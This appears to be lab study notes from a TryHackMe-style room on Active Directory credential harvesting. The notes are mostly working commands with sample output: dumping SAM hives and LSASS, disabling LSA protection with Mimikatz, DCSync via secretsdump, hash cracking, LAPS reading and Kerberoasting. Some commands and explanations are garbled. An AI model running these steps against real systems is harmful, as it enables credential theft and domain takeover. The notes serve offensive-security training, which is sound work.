---
title: "Active Directory - Credential Harvesting"
date: 2026-11-26
weight: 21
---

## 1. Introduction
- Credentials Harvesting is a term for gaining access to user and system credentials. It is a technique to look for or steal stored credentials, including network sniffing, where an attacker captures transmitted credentials. 
- Generally speaking, there are two types of credential harvesting: external and internal. 
    - External credential harvesting most likely involves phishing emails and other techniques to trick a user into entering his username and password. If you want to learn more about phishing emails, we suggest trying the THM Phishing room. Obtaining credentials through the internal network uses different approaches.
    - In this session, the focus will be on harvesting credentials from an internal perspective where a threat actor has already compromised a system and gained initial access. 

## 2. Credential Access
- Credential access is where adversaries may find credentials in compromised systems and gain access to user credentials. It helps adversaries to reuse them or impersonate the identity of a user. 
- Credentials are stored insecurely in various locations in systems:
    - Clear-text files
        - Commands history
            - powershell history at `C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`
        - Configuration files (Web App, FTP files, etc.)
        - Other Files related to Windows Applications (Internet Browsers, Email Clients, etc.)
        - Backup files
        - Shared files and folders
        - Registry
            - look for `password` keyword in registry: `reg query HKLM /f password /t REG_SZ /s`
        - Source code

    - Database files
        - sql server: `.mdf` for primary data file, `.ndf` for optional secondary data files, `.ldf` for transaction log files used in recovery.
        - mysql (oracle): `.frm`, `.ibd`, `.myi`, `my.ini` and `log` files for storing tables, schemas, data, indexes, and logs respecitvely.
        - Extensible Storage engine (ESE/ESENT): windows native, built-in transactional database enginer (JET Blue) used heavily by OS services. It typically creates `.edb` or `.dit` data files alongside `.log`, `.chk`, `.jfr` to ensure crash recovery.
        - sqlite: MOdern windows 10,11 services incresingly rely on embedded sqlite engines (`.db`, `.sqlite`, `sqlite3`) - often paird with `.db-wal` and `.db-shm` files - for lightweight local indexing and state tracking.
        - windows internal database: A stripped down, embedded version of sql server (`.mdf`, `.ldf` files) built directly into windows server to support infrastrucrure roles like Windows  Server Update services (WSUS), Active Directory Rights Management etc.
        - Binary Hives and Structured Logs: Core OS state is also stored in specialized database like binary files, such as Registry hives (eg: `SYSTEM`, `SECURITY`, `SAM`, with `.LOG1`/`.LOG2` files, no extensions) and windows evnt logs files `.evtx`.
    - Memory
        - clear text creds
        - Cached passowrd
        - AD Tickets
    - Password managers
        - Its used to store and manage user's login information for local and internet websites and services.
        - Built-in password managers (windows)
        - ThirdParty: keePass, 1Password, LastPass
    - Enterprise Vaults
    - Active Directory
        - User's descriptions, usually admins leave passwords in descriptons and forget..: `Get-ADUser -Filter * -Properties | select Name,SamAccountName,Description`
        - Group policy SYSVOL, leacked encryption keys let attackers access administrators accounts
        - NTDS, contains AD user's credentials, making it a target for attackers
        - AD Attacks, Misconfiguration makes AD vulnerable to varias attacks
    - Network Sniffing
        - Man in the middle against network protocols to steal NTLM hashes / Kerberos tickets etc._


## 3. Local Windows credentials
- In general, windows OS provides two types of user accounts, Local & Domain.
- Local user's details are stored locally within the windows file system, while domain user's details are stored in the centralized AD.

### 3.1 Keystrokes
- Keylogger is a software or hardware device to monitor and log keyboard typing activities. Keyloggers were intially designed for legitimate purposes such as feedback for software developement or parental control. 
- However, they can be misused to steal data. As a red teamer, hunting for credentials through keyloggers in a busy and interactive environment is a good option. If we know a comprized target has a logged-in user, we can perform keylogging using tools like Metasploit framwork or other.

### 3.2 SEcurity Account Manager
- THe SAM is a microsoft windows db that contains local account information. The SAM db stores these  details in an encrypted format to make them harder to retrieved. Morever, it can not be read and accessed by any users while the windows OS is running. However, there are various way and attacks to dump the content of the SAM DB.
- SAM DB file: `C:\Windows\System32\config\sam`, confirm that you are not able to read it.
```powershell
type: c:\windows\system32\config\sam
#the cannt access the file because it is being used by another process
copy c:\windows\system32\config\sam C:\Users\Administrator\Desktop\
#process cant access the file because it is being used by another process.
```

### 3.3 Metasploit's Hash Dump
- the first method is using the built-in Metaspoit framework feature, hashdump, to get cop of content of SAM DB. MSF uses in-memory injection to the LSASS.exe process to dump copy hashes. 
```bash
# Meterpreter shell
# Get the current user
> getuid
# dump the hashes
> hashdump
```

### 3.4 Volume Shadow copy service
- Here we use Microsoft shadow copy service, which helps perform a volume backup while applications read/write on volumes. You can visit the [Microsoft documentiation page](https://docs.microsoft.com/en-us/windows-server/storage/file-server/volume-shadow-copy-service) for more information about the service.
- More specifically, we will be using `wmic` to create a shadow volume copy. This has to be done through command prompt with the administrator privileges as follows:
    - Run the standard cmd.exe prompt with administrator privileges
    - Execute the wmic command to create a copy shadow of C:drive
    - Verify the shadow copy creation availble.
    - Copy the SAM database from the volume we created in step2.
- Now let's supply what we discussed above and run the cmd.exe with the administrative privileges. Then execute the following wmic command:
```powershell
# step2
wmic shadowcopy call create Volume='C:\'
# Once the commands is executed, lets use `vssadmin`, volume shadow copy service administrative command
# to list and confirm that we have a shadow copy of C: volume
vssadmin list shadows
# output shows we have successfully created a shadow copy volume of (C:) with the following path: 
# \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1
# As mentioned previously, the SAM DB is encrypted either with RC4 or AES encryption algorithms.
# Inorder to decrypt, we need a decryption key which is also stored in following path in C:\
# C:\Windows\System32\Config\system`
# Now let's copy both files (sam & system) from the shadow copy voume we generated to desktop as follows
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\sam C:\users\Administrator\Desktop\sam
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\system
# now we have both required files, transfer them to attacker machine.
```

### 3.5 Registry Hives
- Another possible method for dumping the SAM database content is through the windows registry.
- Windows registry also stores a copy of some of the SAM database content to be used by Windows service. 
- Luckily, we can save the value of the windows registry using the `reg.exe` tool. As previosly mentioned, we need two files to decrypt the SAM database's content.
- Ensure you run the commadn prompt with Administrator privileges
```powershell
reg save HKLM\sam C:\users\Administroator\Desktop\sam.save
reg save HKLM\system C:\users\Administrator\Desktop\system.save

# trasfer the dumps to the attacker machine using the webserver
curl -o webserver1.ps1 https://github.com/secure-77/powershell-http-server.git
powershell -ExecutionPolicy Bypass -File .\webserver.ps1 80

# lets this time decrypt it using one of the impacket tools.
# secretsdump.py, which extracts credentials from system locally and remotely using different techniques

# once both system and sam files are downloaed to the attacker machine
impacket-secretdump -sam sam.save -system system.save LOCAL
# [*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:98d3a787a80d08385cea7fb4aa2a4261:::
# Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
# DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::


# if we compare the output against the NTLM hashes we got from Metasloit hashdump, the result is different.
# the reason is the other accounts belog to Active Directory, and their information is not stored in the System file we have dumped. To decrypt them, we need to dump `SECURITY` file from the windows file,
# which contains the required files to decrypt Active Directory accounts.
```

## 4. Local Security Authority Subsystem Service (LSASS).
- LSASS is a windows process that handles the OS security policy and enforces it on the system.
- It verifies logged in accounts and ensures passwords, hashes, and kerberos tickets.
- windows system stores credentials in the LSASS process to enable users to acces network resources, such as files shares, sharepoint sites, and other network services, without entering credentials every time user connects.

- Thus, the LSASS process is a juicy target for red teamers because it stores sensitive information about the user accounts. The LSASS is commonly abused to dump credentials to either escalate priviliges, steal data, or move laterally.
- Luckily for us, if we have administrator priviliges, we can dump the proces memory of LSASS. Windows system allows us to create a dump file, a snapshot of a given process. this could be done either with the Desktop Access (GUI) or command line.

### 4.1 Using GUI
- To dump any running windows process using the GUI, open the task manager, and from the details tab, find the required process, right click on it, and select "Create Dump file"

- Once the dumping process is finished, a pop up message will show containing the path of the dumped file. Now copy the file and transfer it to the Attacker Machine to extract NTLM hashes

- Note: If we try this on the provided VM, you should get an error the first time this is run, until we fix the registry value in the `Protected LSASS` section later in this task.

### 4.2 Sysinternals Suite
- An alternate way to dump a process if a GUI is not available to us, is by using `ProcDump`.
- ProcDump is a sysinternals process dump utility that runs from the commandline. 
- We can specify a running process, which is in our case is lsass.exe, to be dumped as follows
```powershell
cd C:\Tools\SysinternalsSuite\
procdump.exe -accepteula -ma lsass.exe C:\Tools\Mimikatz\lsass_dump
```

### 4.3 Mimikatz
- We will be using the Mimikatz tool to extract the memory dump of the lsass.exe process
- Remember that the LSASS process is running as a SYSTEM. Thus in order to access users' hashes, we need a system or local administrator permissions. 
```powershell
cd C:\Tools\Mimikatz\
mimikatz.exe
# Enable SeDebugPrivilege
$ privilege::debug
# the memory to dump all cached passwords and hashes from the lsass.exe process using sekurlsa::logonpasswords
$ sekurlsa::logonpasswords
```



### 4.4 Protected LSASS
- In 2012, Microsoft implemented an SLA protection, to keep LSASS from being accessed to extract credentials from memory. 
- This task will show how to disable the LSA protection and dump credentials from memory using the Mimikatz. 
- To enable LSASS protection, we can modify the registry RunAsPPL DWORD value `HKLM\SYSTEM\CurrentControlSet\Control\Lsa` to 1.
- The steps are similar to previous section, which runs the mimikatz execution file with admin privileges and enables the debug mode. If the LSA protection is enabled, we will get an error executing the "sekurlsa::logonpasswords" commands.
```powershell
$ sekurlsa::logonpasswords
# Error kuhl_m_sekurlsa_acquireLSA; Handle on memory (0x000005)

# the command returns a 0x000005 error code message (Access Denied). 
# Lucky for us, Mimikaltz provides a mimidrv.sys driver that works on kernel level to disable the LSA protection. 
# We can import it to Mimikatz by exucuting "!+" as follows
$ !+
# [*] 'mimidrv' service not present
# [+] 'mimidrv' service successfully registered
# [+] 'mimidrv' service ACL to everyone
# [+] 'mimidrv' service started

# Note: If this fails with an isFileExist error, exit mimikatz, navigate to C:\Tools\Mimikatz\ and run the command again.
# Once the driver is loaded, we can disable the LSA protection by executing the following Mimikatz command:
$ !processprotect /process:lsass.exe /remove

# Now, if we try to run the "sekurlsa::logonpasswords" command again, it must be executed successfully and show cached credentials in memory.

```

## 5. Windows Credential Manager
- Credential Manager is a windows feature that stores logon-sensitive information for websites, applications, and networks. It contain login credentials such as usernames, passwords, and internet addresses. There are four credentials categories.
    - Web credentials contain auth details stored in Internet browsers or other applicaitons
    - Windows Credentials conatin windows auth details, such as NTLM or Kerberos
    - Generic credentials contain basic auth details, such as clear text usernames and passwords.
    - Certificate based credentials, there are authentication details based on certificates.

- Note that authentication details are stored on the user's folder and are not shared among windows user accounts. However they are cached in the memory.


### 5.1 Accessing Credentials Manager
- We can access the windows credentials manager through GUI (Control Panel --> User Accounts --> Credential Manager) or the command prompt.
- In this task, the focus will be more on the command prompt.
- we will be using the Microsoft Credentials Manger `vaultcmd` utility. Let's start to enumerate if there are any stored credentials. First we list the current windows vaults available in the windows target.
```powershell
vaultcmd /list
# by default, windows has two vaults, one for web and other for windows machine credentials.

# Let's chack if there are any stored credentials in the web credentials vault by using the `/listproperties
vaultcmd /listproperties:"Web Credentials"
# Vault Properties: Web Credentials
# Location: C:\Users\thm\AppData\Local\Microsoft\Vault\4BF4C442-9B8A-41A0-B380-DD4A704DDB28
# Number of credentials: 1
# Current protection method: DPAPI

# lets try to list more information about the stored credentials
vaultcmd /listcreds:"Web Credentials"
# Credential schema: Windows Web Password Credential
# Resource: internal-app.thm.red
# Identity: THMuser
# Saved By: MSEdge
# Hidden: No
# Roaming: Yes
```

### 5.2 Credentials Dumping
- The vautlcmd is not able show the password, but we can rely on other powershell scripts such as [Get-WebCredentials.ps1](https://github.com/samratashok/nishang/blob/master/Gather/Get-WebCredentials.ps1).
- Ensure to execute powershell with bypass policy to import it as module as follows
```powershell
powershell -ExecutionPolicy Bypass
curl -o Get-WebCredentials.ps1 https://github.com/samratashok/nishang/blob/master/Gather/Get-WebCredentials.ps1
Import-Module Get-WebCredentials.ps1
Get-WebCredentials
# UserName Resource             Password     Properties
# -------- --------             --------     ----------
# THMuser  internal-app.thm.red E4syPassw0rd {[hidden, False], [applicationid, 00000000-0000-0000-0000-000000000000], [application, MSEdge]}

```

### 5.3 RunAs
- An alternative method of taking advatage of stored credentials is by using RunAs. 
- the `/savecred` argument of RunAs allows us to save the credentials of the user in the windows credentials manager. So, the next time we execute as the same user, runas will not ask for the password.
- Another wya to enumerate credentials is by using the `cmdkey`, which is tool to create, delte, and display stored windows credentials. by providing the `/list` arguement, we can show all stored credentials, or we can specify the credntials to display more details.
```powershell
cmdkey /list

# the output show that we have a domain password stored as the `thm\thm-local` user.
# Note that stored credentials could be for other servers too. 
# Now let's use `runas` to execute windows applications as the `thm-local` user.

runas /savecred /user:THM.red\thm-local cmd.exe
# a  new cmd.exe pops up with the command prompt ready to use.
# now run the whoami command to confirm that we are runnig under the desired user.
```

### 5.4 Mimikatz
- Mimikatz is a tool that can dump clear-text passwords stored in the Credential Manager from memory. The steps are similar to those shown in the previous section (Memory dump), but we can specify to show the credentials manager section only this time.

```powershell
C:\Tools\Mimikatz\mimikatz.exe
$ privilege::debug
$ !+
$ !processprotect /process:lsass.exe /remove
$ sekurlsa::credman
```

## 6. NTDS Domain Controller
- New Technologies Directory Services (NTDS) is a database containing all Active Directory Data, inclding objects, attributes, credentials, etc. The NTDS.DTS data consists of three tables as follows:
    - Schema table: it contains types of objects and their relationships
    - Link table: it contain the object's attributes and their values.
    - Data type: it contain users and groups

- NTDs is locataed in `C:\Windows\NTDS` by default, and it is encrypted to prevent data extractin from a lab machine. Accessing the NTDS.dit from the machine runnig is disallowed since the file is used by Active Direcotry and is locked.
- However, there are various ways to gain access to it. This task will discus how to get a copy of the NTDS file using the `ntdsutil` and `dsikshadow` tool and finaly how to dump the fil's content.
- It is important to note that decrypting the NTDS file requires a `system boot` key to attempt to decrypt LSA isolated credentials, which is stored in the `SECURITY` file system. Therefore, we must also dump the securty file containing all requried files to decrypt.


### 6.1 Ntdsutil
- Ntdsutil is a windows utiity to used manage and maintain Active Directory configuraitons. 
- It can be used in various scenarious such as
    - Restore deleted objects in active directory
    - Perform maintance for the AD Database
    - Active directory snapshot management
    - Set Directory Services Restore Mode (DSRM) administrator passwords.
- For more information about Ntdsutil, you may visit the Microsoft documentation `page`.

### 6.2 Local Dumping (No Credentials)
- this is usually done if you have no credentials avaiable but have administrator access to the domain controller.
- Therefore, we will be relying on windows utilities to dump the NTDS file and crack them offline. As a requirement, first, we assume we have administrator access to domain controller.

- To successfully dump the content of the NTDS file we need the following files:
    - `C:\Windows\NTDS\ntds.dit`
    - `C:\Windows\System32\config\SYSTEM`
    - `C:\Windows\System32\config\SECURITY`
- The following is one-line powershell comamdn to dump the NTDS file usng the `ntdsutil` in `C:\temp`
```powershell
powershell "ntdsutil.exe 'ac i ntds' 'ifm' 'create full c:\temp' q q"

        
# now if we check the `c:\temp` directory, we see two folders:
# 1. Active drictory and registry: which contains the three files we need.
# Transfer them to the Attacker mahine and run the secretdump.py script to extract the hashes
impacket-secretsdump -security SECURITY -system SYSTEM -ntds ntds.dit 
# you will find the target system bootkey=0x36c8d26ec0df8b23ce63bcefa6e2d821
```

### 6.3 Remote Dumping (with Credentials)
- In the previous section, we discussed how to get hashes from memory with no credentials in hand.
- In this task, we will be showing how to dump a system and domain controller hashes remotely, which requries credentials, such as passwords or NTLM hashes.
- We also need credentials forusers with administrative access to domain controller or special permissions as discussed in the dc sysc section.

### 6.4 DC Sync
- The DC Sync is a popular attack to perform within ACtive Directory environment to dump credentials remotely. This attack works when an account (special account with necesary persmissions) or AD admin account is comprised that has the following AD permissions:
    - Replicating Directory Changes
    - Replicating Directoyr Changes ALL
    - Replicating Directory Changes in Filter Set
- An adversary takes advantage of these configurations to perform domain replication referred to as "DC Sync". 
- Let's demontrate the attack using a Impacket secretsdump script.
```bash
# -just-dc: for extracting the NTDS data
# thm.red/AD_ADmin_user: authenticated domain user in the form of (domain/user)
impacket-secretsdump -just-dc THM.red/<AD_Admin_User>@10.49.154.36

# Note if we are interested to dump only the NTLM hashes
impacket-secretsdump -just-dc-ntlm THM.red/<AD_Admin_User>@10.49.154.36

# once we obtained hashes, we  can either use the hash for specific user to impersonate him or
# crach the hash using the Cracking tools such hashcat. 
hashcat -m 1000 -a 0 blk_admin_hash.txt /usr/share/wordlist/rockyou.txt
# Passw0rd123
```



## 7. Local ADministrator Password Solution (LAPS)
### 7.1 Group Policy Preferences
- A Windows OS has a built-in Administrator account which can be accessed using a password. Changing passwords in a large Windows environment with many computers is challenging. Therefore, Microsoft implemented a method to change local administrator accounts across workstations using Group Policy Preferences (GPP).
- `GPP` is a tool that allows administrators to create domain policies with embedded credentials. Once the GPP is deployed, different XML files are created in the SYSVOL folder. SYSVOL is an essential component of Active Directory and creates a shared directory on an NTFS volume that all authenticated domain users can access with reading permission.

- The issue was the GPP relevant XML files contained a password encrypted using AES-256 bit encryption. At that time, the encryption was good enough until Microsoft somehow published its private key on `MSDN`. Since Domain users can read the content of the SYSVOL folder, it becomes easy to decrypt the stored passwords. One of the tools to crack the SYSVOL encrypted password is `Get-GPPPassword`.


- In 2015, Microsoft removed storing the encrypted password in the SYSVOL folder. It introduced the Local Administrator Password Solution (LAPS), which offers a much more secure approach to remotely managing the local administrator password.

- The new method includes two new attributes (`ms-mcs-AdmPwd` and `ms-mcs-AdmPwdExpirationTime`) of computer objects in the Active Directory. The `ms-mcs-AdmPwd` attribute contains a clear-text password of the local administrator, while the `ms-mcs-AdmPwdExpirationTime` contains the expiration time to reset the password. LAPS uses `admpwd.dll` to change the local administrator password and update the value of `ms-mcs-AdmPwd`.



### 7.2 Enumerating for LAPS
- The provided VM has the LAPS enabled, so let's start enumerating it. 
```powershell
# First, we check if LAPS is installed in the lab machine, which can be done by checking the `admpwd.dll` path.
dir "C:\Program Files\LAPS\CSE"
# The output confirms that we have LAPS on the machine. 

# Let's check the available commands to use for AdmPwd cmdlets as follows,
Get-Command *AdmPwd*
# Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
# Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
# Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
# Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
# Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
# Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
# Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
# Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS


# Next, we need to find which AD OU has the "All extended rights" attribute that deals with LAPS. 
# We will be using the "Find-AdmPwdExtendedRights" cmdlet to provide the right OU. 
# Note that getting the available OUs could be done in the enumeration step. 
# Our OU target in this example is THMorg. 
# You can use the -Identity *  argument to list all available OUs.
Find-AdmPwdExtendedRights -Identity THMorg
# OU=THMorg,DC=thm,DC=red                       {THM\LAPSReader}


# The output shows that the LAPSReader group in THMorg has the right access to LAPS. 
# Let's check the group and its members.
net groups "LAPSReader"
#bl-admin

# lets identify the user.
net user bk-admin
```

### 7.3 Getting the Password

- We found that the bk-admin user is a member of LAPSReader, so in order to get the LAPS password, we need to compromise or impersonate the bk-admin user. After compromising the right user, we can get the LAPS password using Get-AdmPwdPassword cmdlet by providing the lab machine with LAPS enabled.
```powershell
Get-AdmPwdPassword -ComputerName creds-harvestin
#CREDS-HARVESTIN      CN=CREDS-HARVESTIN,OU=THMorg,DC=thm,DC=red    THMLAPSPassw0rd    2/11/2338 11:05:2...
```
- It is important to note that in a real-world AD environment, the LAPS is enabled on specific machines only. Thus, you need to enumerate and find the right target computer as well as the right user account to be able to get the LAPS password. There are many scripts to help with this, but we included the LAPSToolkit PowerShell script in C:\Tool to try it out.



## 8. Other Attacks
### 8.1 Kerberoasting

- Kerberoasting is a common AD attack to obtain AD tickets that helps with persistence. In order for this attack to work, an adversary must have access to SPN (Service Principal Name) accounts such as IIS User, MSSQL, etc. 
- The Kerberoasting attack involves requesting a Ticket Granting Ticket (TGT) and Ticket Granting Service (TGS). This attack's end goal is to enable privilege escalation and lateral network movement.

- Let's do a quick demo about the attack. First, we need to find an SPN account(s), and then we can send a request to get a TGS ticket. We will perform the Kerberoasting attack from the AttackBox using the GetUserSPNs.py python script. 
```powershell
impacket-GetUsersSPNs -dc-ip 10.48.169.2 THM.red/thm
#http/creds-harvestin.thm.red  svc-thm            2022-06-10 09:47:33.796826  <never>   
# [-] CCache file is not found. Skipping...
# $krb5tgs$23$*svc-user$THM.RED$THM.red/svc-user*$8f5de4211da1cd5715217[*REMOVED*]7bfa3680658dd9812ac061c5            
```
- The output revealed that we have an SPN account, `svc-user`. Once we find the SPN user, we can send a single request to get a TGS ticket for the `srv-user user` using the -request-user argument.
- Now, it is a matter of cracking the obtained TGS ticket using the HashCat tool using -m 13100 mode as follows,
```powershell
hashcat -a 0 -m 13100 spn.hash /usr/share/wordlists/rockyou.txt
```
- Try replicating the steps against the attached VM by finding the SPN user and then performing the Kerberoasting attack. Once you have obtained the ticket, crack it and answer the question below.


### 8.2 AS-REP Roasting
- AS-REP Roasting is the technique that enables the attacker to retrieve password hashes for AD users whose account options have been set to "Do not require Kerberos pre-authentication". This option relies on the old Kerberos authentication protocol, which allows authentication without a password. Once we obtain the hashes, we can try to crack it offline, and finally, if it is crackable, we got a password!
- The attached VM has one of the AD users configured with the "Do not require Kerberos preauthentication" setting. Before performing the AS-REP Roasting, we need a list of domain accounts that should be gathered from the enumeration step. In our case, we created a users.lst list in the tmp directory. The following is the content of our list, which should be gathered during the enumeration process.

- We will be using the Impacket Get-NPUsers script this time as follows,
```bash
impacket-GetNPUsers -dc-ip 10.48.169.2 thm.red/ -userprofile /tmp/users.lst
```
- We specified the IP address of the domain controller with the -dc-ip argument and provided a list of domain users to check against. Once the tool finds the right user with no preauthentication configuration, it will generate the ticket.

- Various cybersecurity and hacking tools also allow cracking the TGTs harvested from Active Directory, including Rubeus and Hashcat. Impacket GetNPUsers has the option to export tickets as John or hashcat format using the -format argument.


### 8.3 SMB Relay Attack

- The SMB Relay attack abuses the NTLM authentication mechanism (NTLM challenge-response protocol). The attacker performs a Man-in-the-Middle attack to monitor and capture SMB packets and extract hashes. For this attack to work, the SMB signing must be disabled. SMB signing is a security check for integrity and ensures the communication is between trusted sources. 


### 8.4 LLMNR/NBNS Poisoning

- Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) help local network machines to find the right machine if DNS fails. For example, suppose a machine within the network tries to communicate with no existing DNS record (DNS fails to resolve). In that case, the machine sends multicast messages to all network machines asking for the correct address via LLMNR or NBT-NS.

- The NBNS/LLMNR Poisoning occurs when an attacker spoofs an authoritative source on the network and responds to the Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) traffic to the requested host with host identification service. If you want to learn more about the attack, we suggest checking THM Breaching AD room.

- The end goal for SMB relay and LLMNR/NBNS Poisoning attacks is to capture authentication NTLM hashes for a victim, which helps obtain access to the victim's account or machine. 


## Conclusion
- The following tools may be worth trying to scan a lab machine (files, memory, etc.) for hunting sensitive information. We suggest trying them out in the enumeration stage.
[Snaffler](https://github.com/SnaffCon/Snaffler)
[Seatbelt](https://github.com/GhostPack/Seatbelt)
[Lazagne](https://www.hackingarticles.in/post-exploitation-on-saved-password-with-lazagne/)






